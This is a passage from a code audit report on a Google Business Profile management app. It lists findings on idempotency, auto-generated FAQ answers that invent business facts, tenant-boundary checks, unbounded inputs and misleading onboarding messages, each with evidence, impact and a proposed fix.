- File: app/actions/posts.ts:126-166 (`publishPost`); app/actions/agent-tool-actions.ts:161-201 (`execute_create_post`); app/actions/media.ts:144-214, 239-306 (`uploadBrandingPhotoAction`, `uploadPhotoToGoogle`)
- Evidence: `publishPost` → `publishLocalPost` (lib/posts/publish-post.ts:147-154) calls `createGooglePost` unconditionally; no idempotency key, no in-flight dedupe, no unique constraint on the content. Media upload runs `startGoogleMediaUpload` → `uploadGoogleMediaBytes` → `createGoogleMediaItem` (media.ts:101-116) each time. (Review replies are safe: Google `updateReply` is an upsert and reviews.ts:99-104 skips identical text.)
- Impact: Double-click, network retry, or an AI tool approval clicked twice creates duplicate public posts/photos on the customer's Google Business Profile and counts twice against `postsPerMonth`.
- Fix: Accept a client-generated `requestId` (uuid) in the schemas, store it in a unique column on `posts`/`media` (or a small idempotency table) and return the existing row on conflict; disable the button while pending in the callers.
- Confidence: confirmed (code path)

#### T1-ACTB-4 · medium · Auto-generated FAQ writes invented facts into the knowledge base used by AI replies

- File: app/actions/knowledge-base.ts:356-1136 (templates), 1216-1418 (`autoGenerateFAQ`)
- Evidence: Templates contain hard factual answers inserted as-is with `confidenceScore: 0.9, source: "auto"` (1397-1404), e.g. nightclub: `"Guests must be 21+ with valid ID."`, `"Valet parking is available."`, `"Smart casual attire is required. No sportswear or sandals."`, `"Yes, we have designated smoking areas."`; restaurant: `"Yes, our restaurant is wheelchair accessible."`, `"Yes, we offer free WiFi for our guests."`, `"Yes, we offer delivery."`; hotel: `"Check-in is at 3:00 PM and check-out is at 12:00 PM."`. The KB is read by AI tools (lib/ai/tools/access.ts:131, lib/ai/tools/operations.ts:189). Template choice is a substring match on business type (1276-1282). All answers are English regardless of locale.
- Impact: AI review replies / chat can tell real customers false policies (age limit, accessibility, parking, hours) for a business that never stated them. Violates the project rule "No invented claims".
- Fix: Insert only answers filled from Google data (hours/address/phone/website/category/services); for the rest insert the question with an empty answer flagged `needs_answer` (or skip), or require owner confirmation before entries are used by AI.
- Confidence: confirmed (code); downstream use by the reply prompt needs verification of how `source: "auto"` entries are weighted

#### T1-ACTB-5 · medium · Editing a knowledge-base entry leaves its old embedding in place

- File: app/actions/knowledge-base.ts:247-262 (`updateKnowledgeEntry`); app/actions/embeddings.ts:145-162
- Evidence: The update sets `question, answer, category, source, updatedAt` only — `embedding` is not cleared. `generateKnowledgeBaseEmbeddingsAction` only picks rows with `isNull(knowledgeBase.embedding)` (embeddings.ts:158). grep over lib/ and drizzle/ found no trigger or code that nulls `embedding` on update.
- Impact: Semantic search (and any AI retrieval over KB vectors) keeps matching the old question/answer text after an owner corrects it; the corrected entry may never be found by meaning.
- Fix: In `updateKnowledgeEntry` set `embedding: null, embeddingUpdatedAt: null` when question/answer change (same for `agent-tool-actions.ts` path, which calls it).
- Confidence: confirmed (no DB trigger found in drizzle/)

#### T1-ACTB-6 · low · `triggerBatchReplyAction` accepts an unbounded review-id array

- File: app/actions/reviews.ts:731-737
- Evidence: `reviewIds: z.array(z.string().uuid(...)).min(1, ...)` — no `.max()`, unlike `publishReplyDraftsSchema` (`.max(50)`, 238-241) and bulk thanks (`BULK_THANKS_MAX`). The ids go into `inArray` (766) and the Inngest event payload (783-788). Quota is enforced later inside lib/inngest/functions/batch-reply.ts:165-195.
- Impact: One call can send thousands of ids (8 MB body limit, next.config.mjs:127) → huge `IN` query and an oversized Inngest event that may fail to send.
- Fix: `.max(100)` (or the plan's remaining replies) on the schema.
- Confidence: confirmed

#### T1-ACTB-7 · low · `generateAIResponse` takes free-form, unbounded text instead of a review id

- File: app/actions/ai-reply.ts:11-17, 59-69
- Evidence: `reviewerName: z.string().min(1)`, `comment: z.string().nullable()`, `businessName: z.string().optional()` — no max lengths, and the review is not loaded from the DB (no `reviewId`, no `verifyReviewOwnership`). Only the location is checked.
- Impact: Any signed-in user can send up to ~8 MB of arbitrary prompt per quota unit (cost amplification; general-purpose LLM access through the reply prompt).
- Fix: Take `reviewId`, verify with `ctx.helpers.verifyReviewOwnership`, read comment/name from `reviews`; or at minimum `.max(4096)` / `.max(200)`.
- Confidence: confirmed

#### T1-ACTB-8 · low · Public, unthrottled category search with unescaped LIKE wildcards

- File: app/actions/search.ts:15-51 (also 248-289 `getHealthStatusAction`)
- Evidence: `createPublicAction`, no `checkRateLimitOrThrow`, `search: z.string().min(1)` (no max), `ilike(googleCategories.displayName, \`%${search}%\`)`—`%`/`\_`in input are not escaped;`regionCode`/`languageCode`unbounded. Its only caller is the signed-in profile editor (app/(dashboard)/…/profile/_components/category-search.tsx:71).`getHealthStatusAction` is also public and unthrottled (DB ping), used by app/status/status-content.tsx:106.
- Impact: Anonymous callers can drive leading-wildcard scans of `google_categories` at will (cheap DoS lever). Health ping is minor.
- Fix: Make `searchCategoriesAction` a `createSafeAction` (or add `checkRateLimitOrThrow` by IP), `.max(100)`, escape `%`/`_`; add a rate limit or cache to the health action.
- Confidence: confirmed

#### T1-ACTB-9 · low · Raw Google error bodies are returned to the browser

- File: app/actions/attributes.ts:351-361, 486-492, 733-735; app/actions/posts.ts:208-211; app/actions/reviews.ts:203-205, 605-607
- Evidence: `throw new Error(\`API error: ${response.status} - ${errorText}\`)`(attributes.ts:360) with the full response text;`getGroupedAttributes`rethrows it (488-492).`handleServerError`returns any generic`Error.message`verbatim (lib/safe-action.ts:376-377). reviews.ts wraps`apiError.message` the same way.
- Impact: Users see raw Google JSON/HTML error payloads (internal resource names, quota project details); untranslated, confusing UI.
- Fix: Log `errorText`, throw a `UserFacingError` with a fixed, translated message (as already done for 401/403/404 at 729-744).
- Confidence: confirmed

#### T1-ACTB-10 · low · `getSentimentSummaryAction` returns failures as successful data

- File: app/actions/analytics/advanced/sentiment.ts:35-41, 77-82
- Evidence: On "not owner" and on any error it `return { success: false, error, code }` from the handler, so `createSafeAction` wraps it as `{ success: true, data: { success: false, … } }`. The only caller, lib/ai/tools/analytics.ts:206-218, checks `result.success` and then passes `result.data` to the model as `sentiment`.
- Impact: The AI assistant receives an error object as "sentiment" and may report zero/invalid sentiment instead of an error.
- Fix: `throw new UserFacingError(...)` in both branches.
- Confidence: confirmed

#### T1-ACTB-11 · low · AI description generation has a feature gate but no quota or rate limit

- File: app/actions/ai-description.ts:108, 195-205
- Evidence: Only `assertFeature(user.id, "descriptionOptimizer")`; usage tracked as `actionType: "analyze"` (lib/ai/adapter.ts:216), which no quota counts (app/data/subscription.ts:105-133 counts reply/chat/post/report/post_publish only). Same pattern: `generateReviewEmbeddingsAction` / `generateKnowledgeBaseEmbeddingsAction` / semantic search (`useCache` is client-controlled, embeddings.ts:220,241) — feature gate only.
- Impact: A paid user (or a script with their session) can call the "smart" model and embeddings API without limit.
- Fix: Add `checkRateLimitOrThrow(user.id, "ai")` (lib/rate-limit) or a quota key.
- Confidence: confirmed

#### T1-ACTB-12 · low · Location sync cooldown is not atomic; response echoes ignored flags

- File: app/actions/sync-enhanced.ts:205-247, 32-36, 260-263
- Evidence: Cooldown is read (207) and `lastSyncAt` written only after five Inngest events are sent (214-247). `syncReviews`/`syncMedia` inputs are never used for dispatch (all five events always fire) but are echoed back as `syncedFeatures`. Same check-then-act in `fetchAndSyncReviews` (reviews.ts:684-700, which never writes `lastSyncAt` itself).
- Impact: Parallel clicks dispatch duplicate full sync fan-outs (extra Google API quota); callers believe they limited the scope.
- Fix: Conditional update first: `UPDATE locations SET last_sync_at = now() WHERE id = $1 AND (last_sync_at IS NULL OR last_sync_at < now() - cooldown) RETURNING id`; drop the unused flags or honour them.
- Confidence: confirmed

#### T1-ACTB-13 · low · `autoGenerateFAQ` duplicate rows on double click

- File: app/actions/knowledge-base.ts:1337-1405
- Evidence: Reads existing questions, then bulk inserts; `knowledge_base` has only `dna_id` and `category` indexes, no unique key (lib/db/schema.ts ~409-410).
- Impact: Two concurrent clicks insert ~20 duplicate FAQ entries each.
- Fix: Unique index on `(dna_id, lower(question))` + `onConflictDoNothing`, or an advisory lock per DNA.
- Confidence: confirmed

#### T1-ACTB-14 · info · Rule/convention violations

- Oversized files (rule: never make >400-line files bigger, split when touched): knowledge-base.ts 1502, attributes.ts 979, reviews.ts 873, chat.ts 602, agent-tool-actions.ts 572, embeddings.ts 555, posts.ts 507, insights.ts 415, media.ts 401. Many handlers exceed 50 lines (e.g. `autoGenerateFAQ` 200 lines, `getGoogleSuggestedAttributes` 178, `executeApprovedAgentToolAction` 415).
- Duplicate ownership helpers instead of `ctx.helpers` (they skip the `isLiveOnGoogle` gate): chat.ts:22-39, insights.ts:49-66, analytics/shared/helpers.ts:28-50, knowledge-base.ts:63-104. Reads only/chat, so not a security hole, but inconsistent.
- attributes.ts:76-114 re-implements token refresh instead of `lib/google/api-client.ts` (`getValidAccessToken`), and on refresh failure returns null without marking the account expired.
- Sequential independent queries (Promise.all rule): embeddings.ts:490-538 (3 stats queries), auto-reply.ts:259-281, ai-reply.ts:35-48, knowledge-base.ts:1230-1259, posts.ts:258-283 / 401-426.
- Unbounded reads: chat.ts:158-168 (all messages of a chat), review-templates.ts:84-91 (all templates).
- Missing max lengths: knowledge-base.ts:31,41 `category`, chat.ts:57 `metadata`, chat.ts:67 `message`, chat.ts:74 `detail`, reviews.ts:821 `search`, attributes.ts:659 `attributes` array.
- Hardcoded English user-visible success strings returned to the UI (not next-intl): knowledge-base.ts:210, 281, 336, 1415; reviews.ts:713, 792; sync-enhanced.ts:95, 149; FAQ template answers.
- Dead input: `posts.ts` imports `businessDna`/`and` etc. fine; `insights.ts` `getLocationCardPerformance` claims "computed exactly like Overview" but uses ms arithmetic (395-398) vs. date arithmetic elsewhere — minor drift risk.

## ACTB · Verified OK

- lib/safe-action.ts: `createSafeAction` authenticates via `supabase.auth.getUser()` before Zod parse; `verifyLocationOwnership` checks location → googleAccounts.profileId = user.id and refuses not-live locations; `verifyReviewOwnership` → location chain.
- Every location/review/post/media/report/template/chat/KB-entry/DNA action in scope checks ownership BEFORE any tenant read or write, and the follow-up queries filter by the same verified id:
  - reviews.ts: postReply (70 before 76), publishReplyDrafts (loads by `id IN … AND locationId`), deleteReviewReply (verifies the review's own locationId), triggerBatchReply (validates every id belongs to the location), getReviewsPage.
  - posts.ts: deletePost filters `posts.id AND posts.locationId` on read and delete; suggestionId update is scoped by locationId (lib/posts/publish-post.ts:275-287).
  - media.ts: deletePhoto filters `media.id AND media.locationId`.
  - chat.ts: all chat-id actions filter `chats.userId = user.id`; messages read only after that check.
  - review-templates.ts / optimize-template.ts: template by `id AND profileId = user.id`.
  - knowledge-base.ts / agent-tool-actions.ts: entry/DNA ownership via join to googleAccounts.profileId; regenerate KB checks DNA owner then requires `dnaId AND locationId` match.
  - assistant-reports: factory verifies location before loader; delete filters `id AND userId` and re-verifies location; AI loaders pass `ctx.user.id` to sources.
  - embeddings.ts: all vector queries are filtered by the verified `locationId` (reviews.locationId / businessDna.locationId); `sql.raw` only embeds numeric model output. No cross-tenant vector leak.
  - listings.ts, auto-reply.ts, insights.ts, attributes.ts, brand-dna.ts, ai-description.ts, review-bulk-thanks.ts (DB re-selects only matching rows), sync-enhanced.ts (checkSyncStatus scoped by profile_id).
- Feature gates: auto-reply enable (`autoReply`) in auto-reply.ts:46 and agent tool; `auto_post` batch mode; semantic search; description optimizer; `aiLearning` for preferences. Quotas: post publish, AI post writes, AI replies (direct, optimize-template, batch via Inngest), AI reports.
- Media upload: mime type is an enum (jpeg/png), decoded size capped at 5 MB, body capped at 8 MB (next.config.mjs:127); bytes go directly to Google — no server-side URL fetch, so no SSRF. Post `imageUrl` is passed to Google, not fetched by the server.
- Places autocomplete: signed-in + `checkRateLimitOrThrow(user.id, "search")`; params set via `URLSearchParams`.
- Review reply double post is harmless (identical-text guard + Google upsert).
- No `console.log`, no explicit `any` in the files reviewed (search.ts:218 `response.json()` is implicitly `any` — minor).

## ACTB · Files reviewed

- app/actions/knowledge-base.ts — 1502 lines — read fully
- app/actions/attributes.ts — 979 lines — read fully
- app/actions/reviews.ts — 873 lines — read fully
- app/actions/chat.ts — 602 lines — read fully
- app/actions/agent-tool-actions.ts — 572 lines — read fully
- app/actions/embeddings.ts — 555 lines — read fully
- app/actions/posts.ts — 507 lines — read fully
- app/actions/insights.ts — 415 lines — read fully
- app/actions/media.ts — 401 lines — read fully
- app/actions/review-templates.ts — 379 lines — read fully
- app/actions/sync-enhanced.ts — 374 lines — read fully
- app/actions/brand-dna.ts — 304 lines — read fully
- app/actions/search.ts — 289 lines — read fully
- app/actions/auto-reply.ts — 288 lines — read fully
- app/actions/ai-description.ts — 218 lines — read fully
- app/actions/optimize-template.ts — 168 lines — read fully
- app/actions/review-bulk-thanks.ts — 119 lines — read fully
- app/actions/ai-reply.ts — 84 lines — read fully
- app/actions/listings.ts — 64 lines — read fully
- app/actions/analytics/index.ts — 6 lines — read fully
- app/actions/analytics/advanced/sentiment.ts — 85 lines — read fully
- app/actions/analytics/shared/helpers.ts — 50 lines — read fully
- app/actions/analytics/shared/sentiment-summary.ts — 149 lines — read fully
- app/actions/analytics/shared/schemas.ts — 19 lines — read fully
- app/actions/analytics/shared/types.ts — 17 lines — read fully
- app/actions/assistant-reports/index.ts — 103 lines — read fully
- app/actions/assistant-reports/factory.ts — 133 lines — read fully
- app/actions/assistant-reports/data-loaders.ts — 126 lines — read fully
- app/actions/assistant-reports/ai-loaders.ts — 131 lines — read fully
- app/actions/assistant-reports/monthly-loader.ts — 94 lines — read fully
- app/actions/assistant-reports/action-plan-loader.ts — 91 lines — read fully
- app/actions/assistant-reports/event-loader.ts — 95 lines — read fully
- (supporting, partial) lib/safe-action.ts 30-420, lib/billing-gate.ts 60-106, lib/posts/publish-post.ts 55-164 + 272-288, app/data/subscription.ts 100-150, lib/google/media-upload.ts 179-209, lib/reviews/review-batch-validation.ts, lib/ai/embeddings.ts 150-165, lib/ai/tools/analytics.ts 195-225

## ACTB · Could not verify

- Whether lib/inngest functions triggered here (`app/sync.location_kb` with `forceRegenerate`, batch reply) re-check ownership/quota beyond batch-reply's reply quota — out of scope files.
- Whether `getPerformanceComparison(..., { forceRefresh: true })` (insights.ts:166-173, 241-248) bypasses a server-side cache and calls Google each time; client-controlled `forceRefresh` could then burn Performance API quota. Needs reading lib/google/performance-service.ts.
- How the reply prompt weights `source: "auto"` KB entries (T1-ACTB-4 severity depends on it).
- `checkSyncStatus` `media_count` reads `metadata->>'logoUrl'` while uploads write the `locations.logo_url` column (media.ts:166-174) — the count may under-report; needs a DB check of where sync stores logo/cover.
- No runtime reproduction of the races (T1-ACTB-2/3/12/13); they are confirmed from code paths only.

# Part DATA

# T1 audit — part DATA (app/data/**, app/onboarding/**)

Repo: /Users/nabel/.friday/worktrees/nnh-ai-studio-6124192d @ cfb4b8e6. Read-only review.

## DATA · Findings

#### T1-DATA-1 · medium · Overview fires the Google performance call for any location id before ownership is checked

- File: app/data/overview.ts:24-53 (doc comment says "No auth check needed here — caller (page.tsx) already verifies via getLocation")
- Evidence:
  - Caller `app/(dashboard)/dashboard/locations/[id]/overview/page.tsx:77` starts it **before** and in parallel with the ownership check:
    ```ts
    // Google data is slow: start it now, stream it in below.
    const performance = getOverviewPerformance(locationId);
    const [location, hub, audit, facts, stats, entitlements] = await Promise.all([
      getLocation(locationId), ...
    ```
    `notFound()` only runs after that. The location layout (`[id]/layout.tsx:51-55`) also checks `getLocation`, but Next renders layout and page concurrently, so it does not stop the page's call from starting.
  - `getOverviewPerformance` → `getPerformanceComparison` → `getLocationPerformance` (lib/google/performance-service.ts:64-136) loads the location by id only (`db.query.locations.findFirst({ where: eq(locations.id, locationId), with: { account: true } })`). There is no owner filter. It then calls `getValidAccessToken` with **that account's** tokens (which may refresh them), calls Google, and writes `location_performance_cache` rows (`cachePerformanceData`, performance-service.ts:749-770).
- Impact: any signed-in user who opens `/dashboard/locations/<someone else's location UUID>/overview` makes the app spend the victim's Google token and API quota and write cache rows for the victim. The data is not shown to the attacker, because `notFound()` fires before render. They need the victim's UUID, so this is hard to exploit. It is still a broken tenant boundary on a path that uses the victim's Google account.
- Fix: in `getOverviewPerformance`, call `await getLocation(locationId)` first and return null when it is null. This is cheap because `getLocation` uses React `cache` and the page calls it anyway. Fix the misleading comment. Optionally harden `getLocationPerformance` / `getSearchKeywords` with an owner-scoped variant for request-time callers.
- Confidence: confirmed by code reading (not reproduced live).

#### T1-DATA-2 · medium · Performance cache rows are read without a limit, and the table only grows

- File: app/data/locations.ts:261-269 (`getLocationsPerformanceSummary`); app/data/audit.ts:150-157 (`perfRows` in `getLocationAudit`)
- Evidence: both read **every** `location_performance_cache` row (including the `metrics` jsonb with `dailyBreakdown`) for the location(s), with no `.limit()` and no period filter:
  ```ts
  .from(locationPerformanceCache)
  .where(inArray(locationPerformanceCache.locationId, locationIds))
  .orderBy(desc(locationPerformanceCache.fetchedAt));
  ```
  Rows are unique per (location_id, period_start, period_end) (performance-service.ts:761-766). Rolling windows (`getDateRange("7d"|"30d"|"90d")`, comparable windows, monthly report months) give new period bounds every day. `grep` finds no purge or cleanup job for this table; the only delete is a cascade when the account or location is deleted.
- Impact: `/dashboard/locations` (all of the user's locations) and every Overview/Audit render load an ever-growing set of jsonb blobs and merge them in JS. Latency and memory grow over time, worst for agency accounts.
- Fix: only read rows whose period overlaps the last ~14 days (e.g. `periodEnd >= now() - 15 days`), or rows from the newest few fetches per location (`DISTINCT ON` / window), plus a scheduled purge of expired rows.
- Confidence: needs verification of the real row counts: `SELECT location_id, count(*) FROM location_performance_cache GROUP BY 1 ORDER BY 2 DESC LIMIT 10;`. Growth and the unbounded read are confirmed by code.

#### T1-DATA-3 · medium · Onboarding ignores server-action failures and reports success anyway

- Files: app/onboarding/\_components/use-onboarding-actions.ts:50-57, 89-102; handle-sync-complete.ts:25-26, 142-145; use-onboarding-sync.ts:389-390
- Evidence: safe actions return `{ success: false, error }` and do not throw (lib/safe-action.ts:181, 351, 377, 416). The hooks never read the result:
  ```ts
  await disconnectGoogleAction();
  addLog(`  ✓ ${t("terminal_disconnect_success") ...}`, "success");
  window.location.href = "/onboarding";
  ...
  await completeOnboardingAction();
  addLog(`  ✓ ${t("terminal_complete_success") ...}`, "success");
  setTimeout(() => { window.location.href = "/dashboard"; }, 500);
  ```
  The `catch` blocks only run on network errors.
- Impact: a failed disconnect shows "Disconnected successfully", reloads /onboarding, and the guard (use-onboarding-guard.ts:76-84) sees the still-connected account and starts the fake sync again. A failed completion sends the user to /dashboard. The dashboard layout (`app/(dashboard)/layout.tsx:141-142`) redirects back to `/onboarding?connected=1`, which restarts the sync animation. The user loops with a success message and no error. The sync cooldown (sync-enhanced.ts:205-210) stops real re-syncs, so the user is just stuck.
- Fix: check `result.success` after each action. On failure, log `result.error` through a translated message and stay on the page (no redirect).
- Confidence: confirmed by code reading.

#### T1-DATA-4 · medium · "Contact support" mails the wrong domain

- File: app/onboarding/\_components/use-onboarding-actions.ts:69-74
- Evidence:
  ```ts
  window.open(
    "mailto:support@nnh.ai?subject=Google Business Profile Issue",
    "_blank",
  );
  ```
  Every other place uses `support@nnh.ae` (messages/en.json:1974, 3870; app/contact/contact-content.tsx:51; app/contact/contact-form.tsx:218; app/privacy/privacy-content.tsx:150). The product deploys to nnh.ae.
- Impact: customers stuck at "no profiles found" email a different domain, so their mail is lost or goes to a third party that may own nnh.ai. The subject is hardcoded English.
- Fix: use `support@nnh.ae` (ideally one shared constant) and a translated subject (`encodeURIComponent(t("support_subject"))`).
- Confidence: confirmed (the string is wrong). Who owns nnh.ai was not checked.

#### T1-DATA-5 · low · Onboarding shows invented "done" claims, including a fixed FAQ count

- File: app/onboarding/\_components/handle-sync-complete.ts:89-123; messages/en.json `onboarding.terminal_faq_created` = "19 FAQ entries created"
- Evidence: after the sync polling finishes, the client prints these lines on `delay()` timers, with no server check: `terminal_business_type_detected`, `terminal_voice_configured`, `terminal_policies_applied`, `terminal_faq_created` ("19 FAQ entries created"), `terminal_embeddings_generated`, `terminal_keywords_extracted`, `terminal_signature_generated`. The real work runs later and asynchronously in Inngest (lib/inngest/functions/sync-location-kb.ts, sync-location-dna.ts), and the number of FAQ entries is not 19 by construction.
- Impact: this breaks the AGENTS.md rule "No invented claims". Users are told AI setup is done (and a specific count) when it may not have started or may fail (paused or not-live locations are skipped, sync-location-kb.ts:55-60).
- Fix: drop these lines, or say "AI setup continues in the background". Remove the hardcoded "19" from en/ar messages.
- Confidence: confirmed by code reading.

#### T1-DATA-6 · low · Hardcoded English UI strings and dead `t() || "fallback"` patterns in onboarding

- Files and lines:
  - onboarding-client.tsx:84-86, 92, 98 (`"Business type set to: …"`, `"Failed to save business type"`, plus a raw `result.error` from the server shown to the user)
  - use-onboarding-guard.ts:82 (`"your account"` goes into `t("terminal_authenticated", { email })`, so Arabic UI shows English)
  - use-onboarding-actions.ts:46-106 (fallback strings), 131 (raw `result.error`)
  - use-onboarding-sync.ts:103, 130-144 (fallbacks)
  - connect-google-step.tsx:75-77, 106, 109, 142
  - business-type-step.tsx:67, 73, 143, 161, 183-184
  - welcome-screen.tsx:71-72, 84, 87, 95, 105-113
  - sync-progress-display.tsx:99
  - Terminal decoration strings (`"$ nnh config --set business-type"`, `"NNH AI Studio v1.1.0"`) are shown text that is stripped only partly by onboarding-side-panel.tsx:34-35.
- Evidence: next-intl `t()` never returns an empty string or null (a missing key throws or returns the key), so every `t(x) || "English"` / `(t(x) ?? "") !== ""` branch is dead or misleading. The hardcoded strings outside `t()` are real.
- Impact: Arabic users see English fragments, and server error text leaks into the UI unlocalised.
- Fix: move the strings to `messages/{en,ar}.json`, delete the fallbacks, and map server errors to translated messages.
- Confidence: confirmed.

#### T1-DATA-7 · low · "Free Trial" badge may be a false claim

- File: app/onboarding/\_components/welcome-screen.tsx:111-114 (`t("welcome_badge_free") || "Free Trial"`; en.json value "Free Trial")
- Evidence: lib/config/subscription-plans.ts defines a `free` plan. No trial configuration was found in the plans config; lib/billing/subscription-sync.ts:5 only accepts Stripe `trialing` status.
- Impact: it may advertise a trial the product does not offer (rule: no invented claims).
- Fix: confirm with the owner. If there is no trial, change the badge to "Free plan".
- Confidence: needs verification (do the Stripe prices or checkout set `trial_period_days`?).

#### T1-DATA-8 · low · Unvalidated `?suggestion=` id goes into a uuid query and crashes the Posts page

- File: app/data/posts.ts:252-270 (`getPendingSuggestions(locationId, includeId)`)
- Evidence: `includeId` comes straight from `searchParams.suggestion` (`app/(dashboard)/dashboard/locations/[id]/posts/page.tsx:101-107, 67`). It is used in `eq(suggestedPosts.id, includeId)`, and `suggested_posts.id` is `uuid` (lib/db/schema.ts:859). A non-UUID value makes Postgres raise 22P02, which rejects the page's `Promise.all`.
- Impact: `/posts?suggestion=x` shows the error boundary instead of the page. The same pattern exists in app/data/media.ts:34-49, which has no `isValidUUID` (mitigated by layout validation, but page and layout render concurrently).
- Fix: `const extraId = includeId !== undefined && isValidUUID(includeId) ? includeId : undefined;` and add `isValidUUID` to `getLocationMedia`.
- Confidence: confirmed by code reading; not reproduced in the browser.

#### T1-DATA-9 · low · `getLocationsPerformanceSummary` has no auth or ownership check of its own

- File: app/data/locations.ts:254-269
- Evidence: it takes `locationIds: string[]` and queries `location_performance_cache` by those ids with no `getCachedAuth` and no join to `google_accounts`. Its only caller (`app/(dashboard)/dashboard/locations/page.tsx:32-35`) passes ids from the user-scoped `getLocations()`, so there is no exposure today.
- Impact: defence in depth only. Every other loader in `app/data` checks ownership itself, so a future caller could easily assume this one does too.
- Fix: join `locations` → `google_accounts` with `profileId = auth user`, or document the trust requirement in the name (e.g. `…ForOwnedIds`).
- Confidence: confirmed.

#### T1-DATA-10 · info · Dead exports

- File: app/data/subscription.ts:170-191 (`getSubscriptionTier`) and 193-196 (`canUseAI`)
- Evidence: `grep` finds `getSubscriptionTier` only in tests/unit/subscription-tier.test.ts. `canUseAI` is not imported anywhere (hooks/use-user-plan.ts has its own `canUseAI` field). The doc comment "three pages need it on almost every render" is stale.
- Fix: delete both and the test (AGENTS.md §3 "Delete what your change makes unused").
- Confidence: confirmed.

#### T1-DATA-11 · info · Small query and convention issues

- app/data/location-limit.ts:42-71: the profile query runs first, then the two account and location queries run in `Promise.all`. All three are independent (all keyed by `uid`), so it could be one `Promise.all` (rule: independent queries in parallel).
- app/data/locations.ts:115-128: the comment says "only active accounts" and the variable is `activeAccountIds`, but the query loads all statuses. That is intended (`isAccountConnected` flag), but the comment and name are wrong.
- app/data/settings.ts:81-82: code comments are in Arabic (rule: comments in English).
- app/data/reviews.ts:134-141: the search term is put into `ilike` without escaping `%`/`_`. This only affects the user's own rows (wildcard surprise, no security impact). The action schema (app/actions/reviews.ts:821) has no max length on `search`.
- app/onboarding/page.tsx: no `metadata` (inherits the root `index: true`), and robots.ts disallows `/onboarding/` but not `/onboarding`. Impact is nil because middleware sends signed-out users to login (lib/supabase/route-access.ts:5). Add `robots: { index: false }` for hygiene.
- app/onboarding/\_components/onboarding-progress-bar.tsx:84-92: decorative connector `<li aria-hidden>` elements inside the `<ol>` inflate the list count for screen readers (minor accessibility issue).

## DATA · Verified OK

- Tenant isolation, location-scoped loaders: `getLocation`, `getLocationAudit`, `getLocationInsights`, `getLocationReviews`, `getLocationSettings`, `getLocationPosts`/`getPostImageChoices`/`getPendingSuggestions`, `getLocationListings`, `getAssistantReports`/`getAssistantReport`, `getOverviewHubData`, `getOverviewFacts`, `getLocationReviewStats`, `getReviewTriage`, `getKeywordProfileTexts`, `getLocationMedia` all check auth and join `locations → google_accounts.profile_id = current user` before reading child tables. Assistant reports are owned twice: `assistantReports.userId` and the account owner.
- Composite loaders (`getMonthlyReportFacts`, `getSearchTermsReportSource`, `getPostingPlanSource`, `getCategorySuggestions`, `getCategoryCheckContent`, `getProfileCompleteness`, `getAuditReportFacts`, `getActionPlanSource`) call `getLocation`/`getProfileCompleteness` (owner-checked) before their unguarded helpers and Google calls (`getSearchKeywords`, `getLocationPerformance`). In `getActionPlanSource` the helpers run in parallel with the check but return nothing until `facts`/`location` are verified; `getAuditReportFacts` checks before its `Promise.all`.
- Loaders that take a `userId` argument (`getReviewAnalysisSource`, `getActionPlanSource`, `getLatestReviewAnalysis`, `loadGoogleAccountRows`, `getEntitlementsForProfile`): callers pass `ctx.user.id` (app/actions/assistant-reports/ai-loaders.ts:44, action-plan-loader.ts:45, app/actions/auth.ts:391/588, lib/billing-gate.ts:76/94) or the server-side owner id in Inngest.
- Caching: no `unstable_cache` or `"use cache"` in app/data or app/onboarding; only React `cache()` (per request). `getCachedAuth` is React `cache` (lib/auth/cached-auth.ts:34). `getSearchKeywords`'s `unstable_cache` key includes `locationId` (performance-service.ts:908-913), and every caller in scope checks ownership first.
- `loadGoogleAccountRows` never selects tokens (app/data/google-accounts.ts:20-28).
- Bounded queries: reviews page (`pageSize` ≤ 100 in the action schema, app/actions/reviews.ts:816-817), posts 100, media 200/60/30/10, suggestions 5, reports 50, triage `BULK_THANKS_MAX`, KB 20, keyword texts 30, top templates 3. Independent queries use `Promise.all` throughout, except location-limit (T1-DATA-11).
- Onboarding OAuth: `signInWithGoogleAction` (app/actions/auth.ts:557-599) is a `createSafeAction`. It sanitises `nextPath` with `sanitizeInternalPath`, creates a signed state plus a nonce in an httpOnly, sameSite=lax cookie scoped to `/auth/callback` with a 10-minute TTL, and takes the login hint only from the user's own account rows, never from client text. The client only does `window.location.href = result.data.authUrl` from the server.
- Skipping onboarding gives no entitlements: `completeOnboardingAction` only sets `profiles.onboarding_completed`. Plan, quotas and location cap come from `subscription_tier`/`paid_locations` (app/data/subscription.ts, location-limit.ts). The dashboard layout still requires a connected Google account (layout.tsx:129-137). `setBusinessTypeAction` validates with `z.enum`.
- The onboarding guard uses the browser Supabase client only for reads (`profiles`, `google_accounts` of `user.id`). All writes go through server actions.
- Re-sync loops in onboarding hit the server cooldown in `triggerGlobalSync` (sync-enhanced.ts:205-210).
- No `any`, no `console.log`, no `dangerouslySetInnerHTML` in the files reviewed.

## DATA · Files reviewed

- app/data/account-sync-notices.ts — 31 lines — read fully
- app/data/action-plan-source.ts — 62 lines — read fully
- app/data/assistant-reports.ts — 133 lines — read fully
- app/data/audit-report-facts.ts — 186 lines — read fully
- app/data/audit.ts — 255 lines — read fully
- app/data/category-check-source.ts — 37 lines — read fully
- app/data/category-suggestions.ts — 80 lines — read fully
- app/data/google-accounts.ts — 35 lines — read fully
- app/data/insights.ts — 242 lines — read fully
- app/data/keyword-profile-texts.ts — 48 lines — read fully
- app/data/listings.ts — 37 lines — read fully
- app/data/location-limit.ts — 102 lines — read fully
- app/data/locations.ts — 563 lines — read fully
- app/data/media.ts — 87 lines — read fully
- app/data/monthly-report-source.ts — 218 lines — read fully
- app/data/overview-hub.ts — 143 lines — read fully
- app/data/overview-reasons.ts — 140 lines — read fully
- app/data/overview.ts — 73 lines — read fully
- app/data/posting-plan-source.ts — 92 lines — read fully
- app/data/posts.ts — 278 lines — read fully
- app/data/profile-completeness.ts — 96 lines — read fully
- app/data/review-analysis-source.ts — 88 lines — read fully
- app/data/review-stats.ts — 122 lines — read fully
- app/data/review-triage.ts — 122 lines — read fully
- app/data/reviews.ts — 223 lines — read fully
- app/data/search-terms-report-source.ts — 101 lines — read fully
- app/data/settings.ts — 161 lines — read fully
- app/data/subscription.ts — 196 lines — read fully
- app/onboarding/\_components/business-type-step.tsx — 188 lines — read fully
- app/onboarding/\_components/connect-google-step.tsx — 213 lines — read fully
- app/onboarding/\_components/handle-sync-complete.ts — 146 lines — read fully
- app/onboarding/\_components/index.ts — 6 lines — read fully
- app/onboarding/\_components/onboarding-progress-bar.tsx — 132 lines — read fully
- app/onboarding/\_components/onboarding-side-panel.tsx — 147 lines — read fully
- app/onboarding/\_components/stat-card.tsx — 35 lines — read fully
- app/onboarding/\_components/status-message.tsx — 76 lines — read fully
